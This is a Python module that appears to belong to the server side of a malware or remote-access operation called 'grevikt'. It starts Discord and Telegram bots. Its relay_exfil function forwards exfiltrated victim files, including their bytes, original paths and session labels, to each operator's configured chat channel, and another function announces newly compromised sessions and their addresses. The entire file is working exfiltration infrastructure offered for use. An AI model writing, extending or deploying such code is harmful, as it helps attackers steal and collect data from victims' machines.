import asyncio
import json
import logging

from .. import database as db

log = logging.getLogger("grevikt.relay")

_discord_relay = None
_telegram_relay = None


async def init_relays():
    global _discord_relay, _telegram_relay
    from .discord_relay import DiscordRelay
    from .telegram_relay import TelegramRelay

    _discord_relay = DiscordRelay()
    _telegram_relay = TelegramRelay()

    await _discord_relay.start()
    await _telegram_relay.start()
    print("[+] Relay bots initialized")


async def stop_relays():
    if _discord_relay:
        await _discord_relay.stop()
    if _telegram_relay:
        await _telegram_relay.stop()


async def relay_exfil(user_id: str, tag: str, filename: str, data: bytes,
                      session_label: str = "", orig_path: str = ""):
    if not user_id:
        return

    configs = await db.get_notification_configs(user_id)
    if not configs:
        return

    for cfg in configs:
        try:
            conf = json.loads(cfg["config_json"]) if isinstance(cfg["config_json"], str) else cfg["config_json"]
        except Exception:
            continue

        if cfg["type"] == "discord":
            if _discord_relay and _discord_relay.ready:
                print(f"[relay] Forwarding {tag} to Discord for user {user_id[:8]}")
                asyncio.create_task(_discord_relay.send_exfil(
                    conf, tag, filename, data, session_label, orig_path))
            else:
                print(f"[relay] Discord not ready (relay={_discord_relay is not None}, ready={getattr(_discord_relay, 'ready', False)})")

        elif cfg["type"] == "telegram":
            if _telegram_relay and _telegram_relay.ready:
                asyncio.create_task(_telegram_relay.send_exfil(
                    conf, tag, filename, data, session_label, orig_path))
            else:
                print(f"[relay] Telegram not ready")


async def relay_session_new(user_id: str, session_id: str, addr: str):
    if not user_id:
        return

    configs = await db.get_notification_configs(user_id)
    for cfg in configs:
        try:
            conf = json.loads(cfg["config_json"]) if isinstance(cfg["config_json"], str) else cfg["config_json"]
        except Exception:
            continue

        if cfg["type"] == "discord" and _discord_relay and _discord_relay.ready:
            asyncio.create_task(_discord_relay.send_session_alert(
                conf, session_id, addr))

        elif cfg["type"] == "telegram" and _telegram_relay and _telegram_relay.ready:
            asyncio.create_task(_telegram_relay.send_session_alert(
                conf, session_id, addr))
